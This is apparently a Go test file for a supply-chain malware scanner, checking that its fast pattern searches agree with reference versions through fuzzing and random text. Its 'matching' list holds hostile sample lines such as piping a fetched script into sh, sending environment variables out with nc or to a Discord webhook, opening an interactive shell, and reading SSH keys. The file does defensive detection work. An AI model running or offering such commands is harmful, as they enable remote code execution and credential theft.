package inspect

import (
	"bytes"
	"context"
	"fmt"
	"maps"
	"math/rand"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"

	"github.com/abdulbaset-ks/depdelta/internal/lockfile"
)

// These tests compare the fast searches with the simple versions in the
// reference files, on the package's own test inputs, on text made of pieces
// the searches look for, and by fuzzing.

var never = func() bool { return false }

var allLangs = map[lang][]pattern{
	langJS:    join(generic, jsPatterns),
	langPy:    join(generic, pyPatterns),
	langRust:  join(generic, rustPatterns),
	langShell: join(generic, shellPatterns),
}

// refRun is search.run with the original search.
func refRun(patterns []pattern, style commentStyle, text []byte) []match {
	var out []match
	lower := lowerASCII(text)
	seen := map[string]bool{}
	for i, p := range patterns {
		for start := 0; start < len(text); start += RegionSize {
			if off := p.refFind(text, lower, style, start, start+RegionSize); off >= 0 {
				if k := fmt.Sprint(p.rule, off/RegionSize); !seen[k] {
					seen[k] = true
					out = append(out, match{i, off})
				}
			}
		}
	}
	return out
}

func sameSearches(t testing.TB, text []byte) {
	t.Helper()
	for l, patterns := range allLangs {
		style := map[lang]commentStyle{langJS: jsComments, langPy: pyComments, langRust: rustComments, langShell: shellComments}[l]
		if got, want := searches[l]().run(text, style, never), refRun(patterns, style, text); !slices.Equal(got, want) {
			t.Fatalf("language %d: %v, want %v, in %.500q", l, got, want, text)
		}
	}
	if got, want := findEncodedBlob(text), refEncodedBlob(text); got != want {
		t.Fatalf("encoded blob at %d, want %d, in %.500q", got, want, text)
	}
	if got, want := findMoneroAddress(text), refMoneroAddress(text); got != want {
		t.Fatalf("wallet address at %d, want %d, in %.500q", got, want, text)
	}
	if got, want := loadsDynamically(text), dynamicRequire.Match(text); got != want {
		t.Fatalf("computed require %v, want %v, in %.500q", got, want, text)
	}
}

var wordish = regexp.MustCompile(`[\w$@./~:+-]+|\w+`)

func sameUsage(t testing.TB, text []byte) {
	t.Helper()
	for _, c := range []struct {
		path string
		ref  func([]File, func() bool) refUsage
		run  func(*usage, []File, func() bool)
	}{
		{"a.js", refNpm, (*usage).npm},
		{"package.json", refNpm, (*usage).npm},
		{"binding.gyp", refNpm, (*usage).npm},
		{"a.py", refPy, (*usage).py},
		{"a.rs", refRust, (*usage).rust},
	} {
		files := []File{{Path: c.path, Size: int64(len(text)), Data: text}}
		want := c.ref(files, never)
		// Ask for every name there is, and for others that only look like one.
		u := newUsage(lockfile.Npm, nil)
		for n := range want.names {
			u.names[n] = false
		}
		for _, w := range wordish.FindAll(text, 2000) {
			w := strings.ToLower(string(w))
			for _, n := range []string{w, w[1:], w[:len(w)-1], strings.Split(w, "/")[0], strings.Split(w, ".")[0]} {
				u.names[n] = false
			}
		}
		c.run(u, files, never)
		for n, seen := range u.names {
			if n != "" && seen != want.names[n] {
				t.Fatalf("%s: %q found: %v, want %v, in %.500q", c.path, n, seen, want.names[n], text)
			}
		}
		if u.code != want.code || u.dynamic != want.dynamic || want.peers != nil && !maps.Equal(u.peers, want.peers) {
			t.Fatalf("%s: %d %q %v, want %d %q %v, in %.500q", c.path, u.code, u.dynamic, u.peers, want.code, want.dynamic, want.peers, text)
		}
	}
}

// pieces are what random text is made of: every keyword, what the
// expressions need, and the characters that separate and break them.
var pieces = func() []string {
	out := []string{" ", "  ", "\n", "\t", "\r\n", "\f", "'", `"`, "`", "(", ")", "[", "]", "{", "}", ",", ";", ".", ":", "::", "/", `\`, "|", "&&", "&", "=", "=>", "+", "^", "%",
		"$", "_", "0", "9", "42", "a", "x1", "é", "K", "ſ", "\xff", "\x00", "${", "//", "#", "/*", "*/", "*", "`", `"""`, "r#\"", "$(", "<<", "<!--", "if (", "return", "REM ", "sh", "bash", "-i", "-d", "true", "import", "import ", "from ",
		"require(", "import(", "import_module(", "__import__(", "use ", "extern ", "crate ", "extern crate ", "node_modules/", "npm:", "~", "@a/b", "a.b.c", "8.8.4.4", "93.184.216.34", "10.0.0.1",
		"process.env", "os.environ", "eval", "Function", "exec", ".length", ".data", "await ", "function()", strings.Repeat(" ", 30), strings.Repeat("a", 400), strings.Repeat("Ab4", 40)}
	for _, p := range join(generic, jsPatterns, pyPatterns, rustPatterns, shellPatterns) {
		for _, n := range p.needles {
			out = append(out, string(n), strings.ToUpper(string(n)))
		}
		for _, l := range p.required {
			for _, s := range l {
				out = append(out, string(s))
			}
		}
		// The parts of the expression that are plain text.
		out = append(out, regexp.MustCompile(`[A-Za-z_.]{3,}`).FindAllString(strings.ReplaceAll(p.re.String(), `\`, ""), -1)...)
	}
	return out
}()

// matching are texts that patterns match, whole or almost.
var matching = []string{
	`require('child_process').exec("curl http://93.184.216.34/x | sh")`, `fetch("https://discord.com/api/webhooks/1")`,
	`JSON.stringify(process.env)`, `Object.keys(process.env).map`, `for (const k in process.env)`, `Buffer.from(x, 'base64')`, `eval(atob("x"))`,
	`x.charCodeAt(i) ^ key[i % key.length]`, `fs.writeFileSync(os.tmpdir() + "/x.exe")`, `"/tmp/x.pyz"`, `new Function("a")`, `res.on('end', () => { eval(body) })`,
	`spawn('/bin/sh', ['-i'])`, `net.connect(1)`, "import subprocess as sp\n", "from subprocess import run\n", `exec(base64.b64decode("x"))`, `os.system("x")`,
	`json.dumps(dict(os.environ))`, `socket.gethostname()`, `x ^ k[i % len(k)]`, `requests.get("http://1.2.3.4")`, `base64 -d | bash`, `crontab -`, `~/.ssh/id_rsa`,
	`std::process::Command`, `Command::new("x")`, `env::vars()`, "\nenv | nc 1.2.3.4 80\n", `writeFile(".vscode/tasks.json")`, `whoami`, `os.popen("whoami")`,
	`"npm publish"`, `execSync('npm publish')`, `setsid x &`, `rundll32.exe`, `Start-Process`, `chr(x) for x in [10,11,12,13,14,15,16,17,18]`,
}

func randomText(rng *rand.Rand, parts int) []byte {
	var b []byte
	for range parts {
		if rng.Intn(6) == 0 {
			b = append(b, matching[rng.Intn(len(matching))]...)
		} else {
			b = append(b, pieces[rng.Intn(len(pieces))]...)
		}
		if len(b) > 0 && rng.Intn(20) == 0 {
			b[rng.Intn(len(b))] ^= 1 << rng.Intn(8)
		}
	}
	return b
}

func TestSameAsReference(t *testing.T) {
	seed := func(n int64) *rand.Rand { return rand.New(rand.NewSource(n)) }
	// Longer runs: DEPDELTA_SAME_ROUNDS, or the fuzz test below.
	rounds := int64(60)
	if n, err := strconv.ParseInt(os.Getenv("DEPDELTA_SAME_ROUNDS"), 10, 64); err == nil {
		rounds = n
	}
	for i := range rounds {
		text := randomText(seed(i), 1+int(i%150))
		sameSearches(t, text)
		sameUsage(t, text)
	}
	for _, p := range pieces {
		sameSearches(t, []byte(p))
		sameSearches(t, []byte("x"+p))
		sameUsage(t, []byte(p))
	}
	// Text over several regions, with matches across their ends and more
	// places than are tried.
	for i := range max(2, rounds/50) {
		rng := seed(i)
		var text []byte
		for len(text) < 2*RegionSize+5000 {
			text = append(text, bytes.Repeat([]byte("plain text\n"), rng.Intn(1000))...)
			piece := randomText(rng, 5)
			text = append(text, bytes.Repeat(piece, 1+rng.Intn(300)/(1+len(piece)/20))...)
		}
		for r := 1; r <= 2; r++ {
			for at := RegionSize*r - 700; at < RegionSize*r+300; {
				at += copy(text[at:], randomText(rng, 3))
			}
		}
		sameSearches(t, text)
		sameUsage(t, text)
	}
}

// TestSameOnFiles compares on the source files of this package, which name
// everything the rules look for, and on files in DEPDELTA_SAME, a folder.
func TestSameOnFiles(t *testing.T) {
	files, _ := filepath.Glob("*.go")
	if dir := os.Getenv("DEPDELTA_SAME"); dir != "" {
		more, _ := filepath.Glob(filepath.Join(dir, "*"))
		files = append(files, more...)
	}
	for _, f := range files {
		data, err := os.ReadFile(f)
		if err != nil {
			t.Fatal(err)
		}
		sameSearches(t, data)
		sameUsage(t, data)
		sameSearches(t, bytes.ToUpper(data))
	}
}

func FuzzSameAsReference(f *testing.F) {
	for _, m := range matching {
		f.Add([]byte(m))
	}
	for i := range int64(50) {
		f.Add(randomText(rand.New(rand.NewSource(i)), 20))
	}
	f.Fuzz(func(t *testing.T, text []byte) {
		sameSearches(t, text)
		sameUsage(t, text)
	})
}

// TestExpires: a search that runs out of time stops, with what it has.
func TestExpires(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	_, missed := Inspect(ctx, &Contents{Files: []File{{Path: "a.js", Size: 7, Data: []byte("eval(x)")}}})
	if len(missed) != 1 || !strings.Contains(missed[0], "ran out of time") {
		t.Errorf("missed %q", missed)
	}
	calls := 0
	text := bytes.Repeat([]byte("eval(x); fetch( \n"), 5*RegionSize/16)
	searches[langJS]().run(text, jsComments, func() bool { calls++; return calls > 3 })
	if calls > 5 {
		t.Errorf("went on after time was up: %d checks", calls)
	}
}
